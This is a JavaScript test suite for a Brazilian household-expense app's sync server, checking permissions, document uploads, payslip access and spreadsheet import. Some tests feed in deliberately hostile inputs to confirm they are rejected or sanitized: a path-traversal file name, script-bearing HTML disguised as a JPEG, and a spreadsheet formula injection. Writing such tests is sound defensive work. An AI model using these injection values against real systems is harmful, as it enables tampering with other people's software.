    nova[cab.indexOf('Grupo')] = 'Essencial'; nova[cab.indexOf('Categoria')] = 'Moradia'; nova[cab.indexOf('Subcategoria')] = 'Luz';
    nova[cab.indexOf('Forma de Pagamento')] = 'Débito'; nova[cab.indexOf('Origem')] = 'Manual'; nova[cab.indexOf('Valor (R$)')] = 300;
    aba.push(nova);
    aba.push(aba[1].slice());
    r = sucesso(sync(conta.estado, conta.sessaoMestre));
    igual(r.tabelas.lancamentos.ids.length, 3);
    igual(new Set(r.tabelas.lancamentos.ids).size, 3, 'IDs únicos');
    const pc = r.tabelas.lancamentos.alterados.find((x) => x.descricao === 'Digitado no PC');
    igual(pc.lancadoPor, 'mestre@exemplo.com');
    aba.splice(1, 1);
    r = sucesso(sync(conta.estado, conta.sessaoMestre));
    igual(r.tabelas.lancamentos.ids.length, 2, 'linha apagada no PC some do app');
  });

  teste('porteiro: lançamento com categoria fora da taxonomia vem marcado para conferir', async () => {
    const conta = await N.novaConta();
    sync(conta.estado, conta.sessaoMestre, [op('lancamentos', 'criar', novoId(), lanc())]);
    N.editarCelula(conta.estado, 'Lançamentos', 2, 'Categoria', 'Inexistente');
    const r = sucesso(sync(conta.estado, conta.sessaoMestre));
    ok(r.tabelas.lancamentos.alterados[0].conferir === true);
    ok(!r.agregados.meses[MES], 'fora dos totais');
  });

  teste('porteiro: sincronização incremental só manda o que mudou', async () => {
    const conta = await N.novaConta();
    const ops = []; for (let i = 0; i < 5; i++) ops.push(op('lancamentos', 'criar', novoId(), lanc({ valor: i + 1 })));
    let r = sucesso(sync(conta.estado, conta.sessaoMestre, ops));
    r = sucesso(sync(conta.estado, conta.sessaoMestre, [op('lancamentos', 'criar', novoId(), lanc({ valor: 77 }))], { cursor: r.cursor, assinatura: r.assinatura }));
    igual(r.tabelas.lancamentos.alterados.length, 1);
    igual(r.tabelas.lancamentos.ids.length, 6);
  });

  teste('porteiro: período offline limita o histórico enviado (RF-49)', async () => {
    const conta = await N.novaConta();
    const velho = C.somarMeses(MES, -8) + '-10';
    sync(conta.estado, conta.sessaoMestre, [op('lancamentos', 'criar', novoId(), lanc({ data: velho })), op('lancamentos', 'criar', novoId(), lanc())]);
    igual(idsDe(sync(conta.estado, conta.sessaoMestre, [], { periodo: 6 }), 'lancamentos').length, 1);
    igual(idsDe(sync(conta.estado, conta.sessaoMestre, [], { periodo: 13 }), 'lancamentos').length, 2);
    igual(idsDe(sync(conta.estado, conta.sessaoMestre, [], { periodo: 0 }), 'lancamentos').length, 2);
  });

  teste('porteiro: totais deixam de fora impostos, investimentos e reembolsável (RF-44)', async () => {
    const conta = await N.novaConta();
    const r = sucesso(sync(conta.estado, conta.sessaoMestre, [
      op('lancamentos', 'criar', novoId(), lanc({ categoria: 'Impostos', subcategoria: 'IRRF', valor: 3000 })),
      op('lancamentos', 'criar', novoId(), lanc({ categoria: 'Investimentos', subcategoria: 'Aplicação Financeira', valor: 30000 })),
      op('lancamentos', 'criar', novoId(), lanc({ grupo: 'Reembolsável', valor: 500 })),
      op('lancamentos', 'criar', novoId(), lanc({ grupo: 'Não essencial', valor: 20 }))
    ]));
    const mes = r.agregados.meses[MES];
    igual(Object.keys(mes), ['Alimentação|Mercado']);
    igual(mes['Alimentação|Mercado'], [0, 20, 1]);
    igual(r.tabelas.lancamentos.ids.length, 2, 'impostos e investimentos nunca vão para o aparelho (só reembolsável e o normal)');
    ok(!JSON.stringify(r).includes('IRRF') || !r.tabelas.lancamentos.alterados.some((l) => l.categoria === 'Impostos'), 'sem linha de imposto');
  });

  teste('porteiro: aprendizado não duplica (mesmo nome vira alteração)', async () => {
    const conta = await N.novaConta();
    const e1 = novoId('E'), e2 = novoId('E');
    let r = sucesso(sync(conta.estado, conta.sessaoMestre, [
      op('estabelecimentos', 'criar', e1, { padrao: 'MP*SHELLBOX', nome: 'Posto', categoria: 'Carro', subcategoria: 'Combustível', grupo: 'Essencial' })]));
    r = sucesso(sync(conta.estado, conta.sessaoMestre, [
      op('estabelecimentos', 'criar', e2, { padrao: 'shellbox', nome: 'Shell Box', categoria: 'Carro', subcategoria: 'Combustível', grupo: 'Essencial' })]));
    igual(r.resultados[0].id_final, e1, 'devolve o id existente');
    igual(r.tabelas.estabelecimentos.ids, [e1]);
    igual(r.tabelas.estabelecimentos.alterados.find((x) => x.id === e1).nome, 'Shell Box');
  });

  // ─────────── Documentos ───────────
  teste('porteiro: documentos — envio, conferência do conteúdo, permissão por tipo e apagar só pelo mestre', async () => {
    const conta = await N.novaConta();
    const sF = N.conectarConvidado(conta, 'bia@exemplo.com');
    const idN = novoId('D'), idX = novoId('D');
    const doc = sucesso(N.pedido(conta.estado, 'documento_enviar', { id: idN, tipo: 'nota', nome: '../../nota.jpg', mime: 'image/jpeg', base64: JPEG }, sF)).documento;
    igual(doc.nome, '.._.._nota.jpg'.replace('.._.._', '.._.._'), 'nome sanitizado');
    ok(!('arquivo' in doc), 'id do arquivo no Drive não vai para o app');
    erroCodigo(N.pedido(conta.estado, 'documento_enviar', { id: idX, tipo: 'extrato', nome: 'e.pdf', mime: 'application/pdf', base64: btoa('%PDF-1.4 xxxxxxxx') }, sF), 'sem_permissao');
    erroCodigo(N.pedido(conta.estado, 'documento_enviar', { id: idX, tipo: 'nota', nome: 'x.jpg', mime: 'image/jpeg', base64: btoa('<html><script>alert(1)</script>') }, sF), 'entrada_invalida', 'HTML disfarçado');
    erroCodigo(N.pedido(conta.estado, 'documento_enviar', { id: idX, tipo: 'nota', nome: 'x.html', mime: 'text/html', base64: btoa('<html>') }, sF), 'entrada_invalida');
    sucesso(N.pedido(conta.estado, 'documento_enviar', { id: idX, tipo: 'extrato', nome: 'extrato.pdf', mime: 'application/pdf', base64: btoa('%PDF-1.4 conteudo') }, conta.sessaoMestre));
    erroCodigo(N.pedido(conta.estado, 'documento_obter', { id: idX }, sF), 'nao_encontrado', 'convidado não abre extrato');
    const ob = sucesso(N.pedido(conta.estado, 'documento_obter', { id: idN }, sF));
    igual(ob.base64, JPEG);
    let r = sucesso(sync(conta.estado, sF));
    igual(r.tabelas.documentos.ids, [idN], 'convidado só vê documentos do tipo permitido');
    erroCodigo(N.pedido(conta.estado, 'documento_apagar', { id: idN }, sF), 'sem_permissao');
    sucesso(N.pedido(conta.estado, 'documento_apagar', { id: idN }, conta.sessaoMestre));
    erroCodigo(N.pedido(conta.estado, 'documento_obter', { id: idN }, conta.sessaoMestre), 'nao_encontrado', 'apagado');
    ok(Object.values(conta.estado.drive.arquivos).some((f) => f.nome === '.._.._nota.jpg' && f.lixeira), 'arquivo foi para a lixeira');
    r = sucesso(sync(conta.estado, sF));
    igual(r.tabelas.documentos.ids, [], 'convidado não vê documento apagado');
  });

  teste('porteiro: transcrição — quem tem IA transcreve a nota de outra pessoa', async () => {
    const conta = await N.novaConta();
    const sF = N.conectarConvidado(conta, 'bia@exemplo.com');
    const idD = novoId('D');
    sucesso(N.pedido(conta.estado, 'documento_enviar', { id: idD, tipo: 'nota', nome: 'nota.jpg', mime: 'image/jpeg', base64: JPEG, status: 'aguardando transcrição' }, sF));
    const idL = novoId();
    const t = sucesso(N.pedido(conta.estado, 'transcricao_concluir', { doc_id: idD, lancamentos: [{ id: idL, dados: lanc({ origem: 'Recibo/Nota', valor: 87.3 }) }],
      itens: [{ id: novoId('I'), dados: { data: HOJE, produto: 'Leite', descricao: 'LEITE 1L', categoria: 'Alimentação', estabelecimento: 'Mercado Sol', quantidade: 2, valorUnitario: 5, valorTotal: 10, lancamento: idL } }] }, conta.sessaoMestre));
    igual([t.lancamentos, t.itens, t.documento.status], [1, 1, 'lido']);
    const r = sucesso(sync(conta.estado, sF));
    const l = r.tabelas.lancamentos.alterados.find((x) => x.id === idL);
    ok(l && l.lancadoPor === 'bia@exemplo.com' && l.documento === idD, 'lançamento fica no nome de quem fotografou');
    erroCodigo(N.pedido(conta.estado, 'transcricao_concluir', { doc_id: idD, lancamentos: [{ id: novoId(), dados: lanc() }] }, conta.sessaoMestre), 'entrada_invalida', 'não transcreve duas vezes');
  });

  teste('porteiro: foto sem IA avisa por e-mail quem tem IA (e não quem enviou)', async () => {
    const conta = await N.novaConta();
    const sF = N.conectarConvidado(conta, 'bia@exemplo.com');
    sucesso(sync(conta.estado, conta.sessaoMestre, [], { ia: true })); // mestre vinculou a IA
    conta.estado.emails.length = 0;
    sucesso(N.pedido(conta.estado, 'documento_enviar', { id: novoId('D'), tipo: 'nota', nome: 'nota.jpg', mime: 'image/jpeg', base64: JPEG, status: 'aguardando transcrição' }, sF));
    igual(conta.estado.emails.map((e) => e.to), ['mestre@exemplo.com'], 'só quem tem IA recebe');
    ok(/transcrever/.test(conta.estado.emails[0].body) && /#\/transcrever/.test(conta.estado.emails[0].body), 'e-mail leva ao atalho');
    conta.estado.emails.length = 0;
    sucesso(N.pedido(conta.estado, 'documento_enviar', { id: novoId('D'), tipo: 'nota', nome: 'n2.jpg', mime: 'image/jpeg', base64: JPEG, status: 'anexo' }, sF));
    igual(conta.estado.emails.length, 0, 'anexo comum não gera aviso');
  });

  // ─────────── Holerites completos e aba de entrada ───────────
  teste('porteiro: holerites completos só para quem tem permissão (padrão: só o mestre)', async () => {
    const conta = await N.novaConta();
    const sF = N.conectarConvidado(conta, 'bia@exemplo.com');
    const idH = novoId('H');
    const hol = { dataCredito: HOJE, competencia: '11/2026', tipo: 'Mensal', proventos: 5000, descontos: 1200, irrf: 400, inss: 500, liquido: 3800, detalhe: 'teste', observacoes: '' };
    let r = sucesso(sync(conta.estado, conta.sessaoMestre, [op('holerites', 'criar', idH, hol)]));
    igual(r.resultados[0].status, 'ok', 'mestre grava');
    igual(r.tabelas.holerites.ids, [idH], 'mestre vê');
    r = sucesso(sync(conta.estado, sF, [op('holerites', 'criar', novoId('H'), hol)]));
    igual(r.resultados[0].status, 'recusado', 'convidado sem permissão não grava');
    igual(r.tabelas.holerites.ids, [], 'convidado sem permissão não recebe nada');
    ok(!JSON.stringify(r).includes('3800'), 'nenhum valor do holerite vaza na resposta');
    const perms = Object.assign(C.permissoesPadrao(), { holerites_ver: true });
    sucesso(N.pedido(conta.estado, 'pessoa_atualizar', { email: 'bia@exemplo.com', nome: 'bia', permissoes: perms, restritas: [] }, conta.sessaoMestre));
    r = sucesso(sync(conta.estado, sF));
    igual(r.tabelas.holerites.ids, [idH], 'com "Holerites completos: ver" recebe');
    r = sucesso(sync(conta.estado, sF, [op('holerites', 'alterar', idH, Object.assign({}, hol, { liquido: 1 }), 1)]));
    igual(r.resultados[0].status, 'recusado', 'ver não é editar');
    r = sucesso(sync(conta.estado, conta.sessaoMestre, [op('holerites', 'criar', novoId('H'), Object.assign({}, hol, { dataCredito: '2026-13-40' }))]));
    igual(r.resultados[0].status, 'recusado', 'data inválida recusada');
  });

  teste('porteiro: aba "Entrada de Despesas" — linha válida vai para Lançamentos, inválida fica com o motivo', async () => {
    const conta = await N.novaConta();
    const aba = linhasAba(conta.estado, 'Entrada de Despesas');
    const cab = aba[0];
    const linha = (o) => { const l = cab.map(() => ''); Object.keys(o).forEach((k) => { l[cab.indexOf(k)] = o[k]; }); return l; };
    aba.push(linha({ 'Data': new Date(2026, 10, 20, 12), 'Descrição': 'Farmácia PC', 'Valor (R$)': 45.9, 'Categoria': 'Saúde', 'Subcategoria': 'Farmácia',
      'Tipo (Essencial/Não essencial)': 'Essencial', 'Forma de Pagamento': 'Pix', 'Estabelecimento': 'Drogaria X' }));
    aba.push(linha({ 'Data': new Date(2026, 10, 21, 12), 'Descrição': 'Sem valor', 'Categoria': 'Saúde', 'Subcategoria': 'Farmácia' }));
    const r = sucesso(sync(conta.estado, conta.sessaoMestre));
    const l = r.tabelas.lancamentos.alterados.find((x) => x.descricao === 'Farmácia PC');
    ok(l && l.valor === 45.9 && l.data === '2026-11-20' && l.origem === 'Planilha' && l.lancadoPor === 'mestre@exemplo.com', 'movida: ' + JSON.stringify(l));
    ok(!r.tabelas.lancamentos.alterados.some((x) => x.descricao === 'Sem valor'), 'inválida não entra');
    const depois = linhasAba(conta.estado, 'Entrada de Despesas').filter((x) => x.some((c) => c !== '' && c !== null));
    igual(depois.length, 2, 'cabeçalho + a linha com erro');
    igual(depois[1][cab.indexOf('Descrição')], 'Sem valor', 'o que foi digitado não é apagado');
    ok(/^Não lançado/.test(depois[1][cab.indexOf('Situação (preenchida pelo app)')]), 'motivo escrito na Situação');
    const r2 = sucesso(sync(conta.estado, conta.sessaoMestre, [], { cursor: r.cursor, assinatura: r.assinatura }));
    ok(!(r2.tabelas.lancamentos.alterados || []).some((x) => x.descricao === 'Farmácia PC'), 'não lança duas vezes');
  });

  // ─────────── NFC-e ───────────
  // ─────────── Melhorias e IA por aparelho (08/12/2026) ───────────
  teste('porteiro: melhorias — qualquer um sugere, vê só as suas; o mestre vê todas e muda status/resposta', async () => {
    const conta = await N.novaConta();
    const sF = N.conectarConvidado(conta, 'bia@exemplo.com');
    const sG = N.conectarConvidado(conta, 'caio@exemplo.com');
    const idB = novoId('S'), idC = novoId('S');
    let r = sucesso(sync(conta.estado, sF, [op('melhorias', 'criar', idB, { texto: 'Mostrar preço por kg', tela: 'Compras', status: 'feita', resposta: 'eu mesma' })]));
    igual(r.resultados[0].status, 'ok', 'convidado sugere');
    const minha = r.tabelas.melhorias.alterados.find((x) => x.id === idB);
    igual(minha.status, 'nova', 'convidado não escolhe o status (sempre nasce "nova")');
    igual(minha.resposta, '', 'nem a resposta');
    sucesso(sync(conta.estado, sG, [op('melhorias', 'criar', idC, { texto: 'Modo escuro', tela: '' })]));
    r = sucesso(sync(conta.estado, sF));
    igual(r.tabelas.melhorias.ids, [idB], 'cada convidado vê só as próprias');
    r = sucesso(sync(conta.estado, sG, [op('melhorias', 'alterar', idB, { texto: 'hack' }, 1)]));
    igual(r.resultados[0].status, 'recusado', 'não mexe na dos outros');
    r = sucesso(sync(conta.estado, sF, [op('melhorias', 'criar', novoId('S'), { texto: '   ' })]));
    igual(r.resultados[0].status, 'recusado', 'texto vazio recusado');
    r = sucesso(sync(conta.estado, conta.sessaoMestre));
    igual(r.tabelas.melhorias.ids.slice().sort(), [idB, idC].sort(), 'mestre vê todas');
    r = sucesso(sync(conta.estado, conta.sessaoMestre, [op('melhorias', 'alterar', idB, { texto: 'Mostrar preço por kg', tela: 'Compras', status: 'em análise', resposta: 'Na próxima versão' }, 1)]));
    igual(r.resultados[0].status, 'ok', 'mestre muda status e responde');
    r = sucesso(sync(conta.estado, sF));
    const vista = r.tabelas.melhorias.alterados.find((x) => x.id === idB);
    igual([vista.status, vista.resposta], ['em análise', 'Na próxima versão'], 'quem sugeriu vê a resposta');
    r = sucesso(sync(conta.estado, sF, [op('melhorias', 'alterar', idB, { texto: 'mudei' }, 2)]));
    igual(r.resultados[0].status, 'recusado', 'depois de analisada o autor não edita mais');
    r = sucesso(sync(conta.estado, sF, [op('melhorias', 'excluir', idB, null, 2)]));
    igual(r.resultados[0].status, 'recusado', 'nem apaga');
    r = sucesso(sync(conta.estado, conta.sessaoMestre, [op('melhorias', 'alterar', idC, { texto: 'Modo escuro', status: 'inventado' }, 1)]));
    igual(r.tabelas.melhorias.alterados.find((x) => x.id === idC).status, 'nova', 'status fora da lista vira "nova"');
    const aba = linhasAba(conta.estado, 'Melhorias');
    ok(aba[0].indexOf('Melhoria') >= 0 && aba[0].indexOf('Status') >= 0 && aba.length === 3, 'aba Melhorias na planilha do mestre');
  });

  teste('porteiro: "IA vinculada" é por aparelho — o celular sem chave não desliga a IA do computador', async () => {
    const conta = await N.novaConta();
    const sF = N.conectarConvidado(conta, 'bia@exemplo.com');
    const c = sucesso(N.pedido(conta.estado, 'pessoa_convidar', { email: 'mestre@exemplo.com', enviarEmail: false }, conta.sessaoMestre));
    const sPC = sucesso(N.pedido(conta.estado, 'resgatar_convite', { codigo: N.segredoDoCodigo(c.codigo), aparelho: 'Computador (Claude Code)' })).sessao;
    let r = sucesso(sync(conta.estado, sPC, [], { ia: true }));
    ok(r.pessoa.ia && r.pessoa.iaNesteAparelho, 'computador liga a IA');
    r = sucesso(sync(conta.estado, conta.sessaoMestre, [], { ia: false }));
    ok(r.pessoa.ia === true && r.pessoa.iaNesteAparelho === false, 'celular sem chave: a pessoa continua com IA (no outro aparelho)');
    r = sucesso(sync(conta.estado, sF));
    igual(r.casa.comIa, ['mestre'], 'a casa vê que o mestre tem IA');
    conta.estado.emails.length = 0;
    sucesso(N.pedido(conta.estado, 'documento_enviar', { id: novoId('D'), tipo: 'nota', nome: 'nota.jpg', mime: 'image/jpeg', base64: JPEG, status: 'aguardando transcrição' }, sF));
    igual(conta.estado.emails.map((e) => e.to), ['mestre@exemplo.com'], 'foto de outra pessoa avisa o mestre');
    const lista = sucesso(N.pedido(conta.estado, 'pessoas_listar', {}, conta.sessaoMestre));
    const pc = lista.pessoas.find((p) => p.papel === 'mestre').aparelhos.find((a) => a.aparelho === 'Computador (Claude Code)');
    ok(pc && pc.ia === true, 'a lista de aparelhos mostra onde está a IA');
    sucesso(N.pedido(conta.estado, 'sessao_revogar', { id: pc.id }, conta.sessaoMestre));
    r = sucesso(sync(conta.estado, sF));
    igual(r.casa.comIa, [], 'desconectar o computador desliga a IA da pessoa');
  });

  teste('porteiro: não existe consulta automática à SEFAZ (o portal tem verificação anti-robô; o app não a contorna)', async () => {
    const conta = await N.novaConta();
    erroCodigo(N.pedido(conta.estado, 'nfce_consultar', { url: 'https://sat.sef.sc.gov.br/nfce/consulta?p=1' }, conta.sessaoMestre), 'entrada_invalida');
    igual(conta.estado.chamadasFetch.length, 0, 'porteiro não acessou nenhum site');
  });

  // ─────────── Importação da planilha antiga ───────────
  teste('porteiro: importar planilha antiga remapeia categorias e não importa duas vezes', async () => {
    const conta = await N.novaConta();
    const E = window.EmuladorGAS;
    const idVelha = E.criarPlanilha(conta.estado, 'Controle_Gastos');
    const p = conta.estado.planilhas[idVelha];
    p.abas.push({ nome: 'Lançamentos', formatos: {}, maxLinhas: 1000, maxColunas: 26, valores: [
      ['Data', 'Descrição', 'Grupo', 'Categoria', 'Subcategoria', 'Forma de Pagamento', 'Origem', 'Valor (R$)', 'Observações'],
      [new Date(2026, 9, 7, 0), 'Operadora', 'Essencial', 'Diversos', 'Telefone/Celular', 'Débito', 'Extrato Bancário', 99.9, ''],
      [new Date(2026, 9, 15, 0), 'Academia Exemplo', 'Essencial', 'Diversos', 'Academia', 'Pix', 'Extrato Bancário', 240, ''],
      [new Date(2026, 9, 16, 0), '=HYPERLINK("x")', 'Essencial', 'Novinha', 'Sub nova', 'Pix', 'Extrato Bancário', 10, '']] });
    p.abas.push({ nome: 'Historico_Precos_Produto', formatos: {}, maxLinhas: 1000, maxColunas: 26, valores: [
      ['Data', 'Produto', 'Descrição Específica', 'Categoria', 'Estabelecimento', 'Quantidade', 'Valor Unitário (R$)', 'Valor Total (R$)', 'Origem/Ref', 'Observações', 'Marca', 'Unidade/Volume', 'Valor por Unidade Padrão (R$)', 'Unidade Padrão'],
      [new Date(2026, 9, 7, 0), 'Leite', 'Leite Marca X 1L', 'Alimentação', 'Mercado Sol', 2, 5, 10, 'Nota 1', '', 'Marca X', '1 L', 5, 'R$/L']] });
    const res = N.rodar(conta.estado, "importarPlanilhaAntiga('https://docs.google.com/spreadsheets/d/" + idVelha + "/edit')");
    igual([res.lancamentos, res.itens], [3, 1]);
    igual(res.taxonomiaNova, ['Novinha/Sub nova']);
    const r = sucesso(sync(conta.estado, conta.sessaoMestre, [], { periodo: 0 }));
    const cats = r.tabelas.lancamentos.alterados.map((l) => l.categoria + '/' + l.subcategoria).sort();
    igual(cats, ['Moradia/Telefone/Celular', 'Novinha/Sub nova', 'Saúde/Academia']);
    ok(!JSON.stringify(conta.estado.planilhas[conta.estado.planilhaAtiva]).includes('#FORMULA!'), 'fórmula importada vira texto');
    let erro = null;
    try { N.rodar(conta.estado, "importarPlanilhaAntiga('https://docs.google.com/spreadsheets/d/" + idVelha + "/edit')"); } catch (e) { erro = e; }
    ok(erro && /já foi importada/.test(erro.message), 'não importa duas vezes');
    ok(Object.values(conta.estado.drive.arquivos).some((f) => /^Backup .*importação/.test(f.nome)), 'backup antes de importar');
  });

  // ─────────── Robustez ───────────
  teste('porteiro: sequência reservada em blocos nunca repete número após queda', async () => {
    const conta = await N.novaConta();
    const r1 = sucesso(sync(conta.estado, conta.sessaoMestre, [op('lancamentos', 'criar', novoId(), lanc())]));
    const seqGravado = Number(conta.estado.props.SEQ);
    ok(seqGravado >= r1.cursor, 'cursor nunca passa do reservado');
    const r2 = sucesso(sync(conta.estado, conta.sessaoMestre, [op('lancamentos', 'criar', novoId(), lanc())], { cursor: r1.cursor, assinatura: r1.assinatura }));
    igual(r2.tabelas.lancamentos.alterados.length, 1, 'nova linha chega mesmo com cursor no topo do bloco');
  });

  teste('porteiro: aguenta 1.500 lançamentos com folga', async () => {
    const conta = await N.novaConta();
    const ops = [];
    for (let i = 0; i < 300; i++) ops.push(op('lancamentos', 'criar', novoId(), lanc({ data: C.somarMeses(MES, -(i % 12)) + '-0' + (1 + i % 9), valor: 10 + i })));
    for (let k = 0; k < 5; k++) sucesso(sync(conta.estado, conta.sessaoMestre, ops.map((o) => Object.assign({}, o, { id: novoId(), op_id: 'x' + Math.random() }))));
    const t0 = performance.now();
    const r = sucesso(sync(conta.estado, conta.sessaoMestre));
    const ms = performance.now() - t0;
    igual(r.tabelas.lancamentos.ids.length, 1500);
    ok(ms < 4000, 'sincronização completa em ' + Math.round(ms) + ' ms');
    ok(JSON.stringify(r).length < 1500000, 'resposta ' + JSON.stringify(r).length + ' bytes');
  });
})();
